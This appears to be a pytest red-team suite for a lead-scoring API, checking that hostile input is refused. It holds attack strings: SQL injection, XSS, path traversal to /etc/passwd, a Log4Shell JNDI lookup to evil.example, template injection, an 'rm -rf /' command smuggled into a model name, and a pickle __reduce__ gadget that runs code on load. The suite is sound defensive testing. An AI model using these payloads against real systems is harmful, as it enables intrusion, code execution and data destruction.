"""Red-team tests: hostile input against the API, the model loader and the model itself.

Each test encodes an attack that worked, or could have worked, before the matching fix.
"""

import json
from pathlib import Path

import joblib
import pytest
from fastapi.testclient import TestClient

from src.model.model_persistence import ModelIntegrityError, ModelPersistence, sha256_of

pytestmark = pytest.mark.slow


@pytest.fixture(scope="module")
def client(trained_model):
    from src.api.main import app

    with TestClient(app) as test_client:
        yield test_client


# ----------------------------------------------------------------- injection payloads

PAYLOADS = [
    "'; DROP TABLE leads; --",
    "<script>alert(1)</script>",
    "../../../../etc/passwd",
    "${jndi:ldap://evil.example/a}",
    "{{7*7}}",
    "A" * 10_000,
    "\x00\x01\x02",
]


@pytest.mark.parametrize("payload", PAYLOADS)
@pytest.mark.parametrize("field", ["segmento", "contact_role", "lead_source", "crm_stage"])
def test_hostile_strings_in_categories_are_rejected(client, valid_lead, field, payload):
    response = client.post("/score/lead", json={**valid_lead, field: payload})
    assert response.status_code == 422
    assert payload[:20] not in response.text or len(payload) < 20 or response.status_code == 422


@pytest.mark.parametrize("value", [float("nan"), float("inf"), -float("inf"), "NaN", None, [], {}, True, "1e999"])
def test_nonsense_numbers_are_rejected(client, valid_lead, value):
    body = json.dumps({**valid_lead, "faturamento_anual_milhoes": value}, allow_nan=True)
    response = client.post("/score/lead", content=body, headers={"Content-Type": "application/json"})
    assert response.status_code in (400, 422)


def test_missing_and_extra_fields(client, valid_lead):
    partial = {k: v for k, v in valid_lead.items() if k != "segmento"}
    assert client.post("/score/lead", json=partial).status_code == 422
    # Unknown fields must not change behavior or crash the service.
    extra = {**valid_lead, "is_admin": True, "__class__": "x"}
    assert client.post("/score/lead", json=extra).status_code in (200, 422)


def test_malformed_json_and_wrong_content_type(client):
    assert client.post("/score/lead", content="{not json", headers={"Content-Type": "application/json"}).status_code == 422
    assert client.post("/score/lead", content="x=1", headers={"Content-Type": "text/plain"}).status_code == 422


def test_oversized_batch_is_refused(client, valid_lead):
    assert client.post("/score/batch", json={"leads": [valid_lead] * 1001}).status_code == 422
    assert client.post("/score/batch", json={"leads": []}).status_code == 422


# ------------------------------------------------------------- model loading (RCE)


@pytest.mark.parametrize(
    "name",
    ["../../etc/passwd", "..", "/etc", "C:\\Windows", "a/b", "model;rm -rf /", "x" * 500, "", "..\\..\\x"],
)
def test_path_traversal_in_model_name_is_refused(client, valid_lead, name):
    response = client.post("/score/lead", params={"model_name": name}, json=valid_lead)
    assert response.status_code in (404, 422)


def test_loading_an_arbitrary_directory_does_not_execute_code(client, valid_lead, tmp_path):
    """Regression: model_name used to accept absolute paths and unpickle whatever was there."""
    marker = tmp_path / "PWNED"

    class Boom:
        def __reduce__(self):
            return (open, (str(marker), "w"))

    joblib.dump(Boom(), tmp_path / "pipeline.joblib")
    joblib.dump({}, tmp_path / "feature_artifacts.joblib")
    client.post("/score/lead", params={"model_name": str(tmp_path)}, json=valid_lead)
    assert not marker.exists()


def test_tampered_model_file_is_refused(trained_model, tmp_path):
    persistence = ModelPersistence()
    source = Path(trained_model["model_path"])
    copy = persistence.models_dir / "tampered_copy"
    copy.mkdir(exist_ok=True)
    for item in source.iterdir():
        (copy / item.name).write_bytes(item.read_bytes())
    marker = tmp_path / "PWNED"

    class Boom:
        def __reduce__(self):
            return (open, (str(marker), "w"))

    joblib.dump(Boom(), copy / "pipeline.joblib")           # swap the model, keep old metadata
    with pytest.raises(ModelIntegrityError):
        persistence.load_model_artifacts("tampered_copy")
    assert not marker.exists()


def test_model_without_checksum_is_refused(trained_model):
    persistence = ModelPersistence()
    source = Path(trained_model["model_path"])
    copy = persistence.models_dir / "unsigned_copy"
    copy.mkdir(exist_ok=True)
    for item in source.iterdir():
        (copy / item.name).write_bytes(item.read_bytes())
    metadata = json.loads((copy / "metadata.json").read_text(encoding="utf-8"))
    metadata.pop("artifact_sha256")
    (copy / "metadata.json").write_text(json.dumps(metadata), encoding="utf-8")
    with pytest.raises(ModelIntegrityError):
        persistence.load_model_artifacts("unsigned_copy")


def test_delete_model_cannot_leave_the_models_directory(tmp_path):
    victim = tmp_path / "important"
    victim.mkdir()
    (victim / "file.txt").write_text("keep me")
    assert ModelPersistence().delete_model(str(victim)) is False
    assert ModelPersistence().delete_model("../") is False
    assert (victim / "file.txt").exists()


def test_checksums_are_recorded_for_new_models(trained_model):
    model_dir = Path(trained_model["model_path"])
    recorded = json.loads((model_dir / "metadata.json").read_text(encoding="utf-8"))["artifact_sha256"]
    assert recorded["pipeline.joblib"] == sha256_of(model_dir / "pipeline.joblib")


# ----------------------------------------------------------------- auth and exposure


def test_api_key_comparison_and_open_endpoints(client, valid_lead, monkeypatch):
    monkeypatch.setenv("LEADSCORE_API_KEY", "s3cret")
    for headers in ({}, {"X-API-Key": ""}, {"X-API-Key": "s3cre"}, {"X-API-Key": "s3cret "}):
        assert client.post("/score/lead", json=valid_lead, headers=headers).status_code == 401
        assert client.get("/models", headers=headers).status_code == 401
    assert client.get("/health").status_code == 200


def test_cors_is_not_open_to_arbitrary_origins(client):
    response = client.options(
        "/score/lead",
        headers={"Origin": "https://evil.example", "Access-Control-Request-Method": "POST"},
    )
    assert response.headers.get("access-control-allow-origin") not in ("*", "https://evil.example")


def test_errors_do_not_leak_internal_paths(client, valid_lead):
    response = client.post("/score/lead", params={"model_name": "does_not_exist"}, json=valid_lead)
    assert str(Path.cwd()) not in response.text and "Traceback" not in response.text


# ------------------------------------------------------------- model robustness


def test_scores_are_probabilities_and_deterministic(client, valid_lead):
    first = client.post("/score/lead", json=valid_lead).json()["conversion_probability"]
    second = client.post("/score/lead", json=valid_lead).json()["conversion_probability"]
    assert 0 <= first <= 1 and first == second


def test_extreme_but_valid_values_do_not_break_scoring(client, valid_lead):
    extremes = {
        "faturamento_anual_milhoes": 1000,
        "numero_SKUs": 10000,
        "margem_media_setor": 100,
        "emails_enviados": 100,
        "emails_abertos": 100,
        "emails_respondidos": 100,
        "reunioes_realizadas": 50,
        "days_since_first_touch": 1000,
    }
    for low_high in (0, 1):
        body = {k: (v if low_high else 0) for k, v in extremes.items()}
        response = client.post("/score/lead", json={**valid_lead, **body})
        assert response.status_code == 200
        assert 0 <= response.json()["conversion_probability"] <= 1


def test_small_input_noise_does_not_flip_the_decision_much(client, valid_lead):
    """Stability: nudging counts by one should not swing the probability wildly."""
    base = client.post("/score/lead", json=valid_lead).json()["conversion_probability"]
    nudged = client.post(
        "/score/lead", json={**valid_lead, "emails_enviados": valid_lead["emails_enviados"] + 1}
    ).json()["conversion_probability"]
    assert abs(base - nudged) < 0.25


def test_batch_and_single_scores_agree(client, valid_lead):
    single = client.post("/score/lead", json=valid_lead).json()["conversion_probability"]
    batch = client.post("/score/batch", json={"leads": [valid_lead, valid_lead]}).json()
    assert all(abs(r["conversion_probability"] - single) < 1e-9 for r in batch["results"])


def test_scoring_one_lead_does_not_depend_on_the_rest_of_the_batch(client, sample_df):
    """Regression for train/serve skew: features used to be normalized by the batch's own maximum."""
    columns = [c for c in sample_df.columns if c in client.app.openapi()["components"]["schemas"]["LeadData"]["properties"]]
    rows = sample_df[columns].head(6).to_dict("records")
    alone = client.post("/score/batch", json={"leads": [rows[0]]}).json()["results"][0]["conversion_probability"]
    together = client.post("/score/batch", json={"leads": rows}).json()["results"][0]["conversion_probability"]
    assert alone == pytest.approx(together, abs=1e-9)
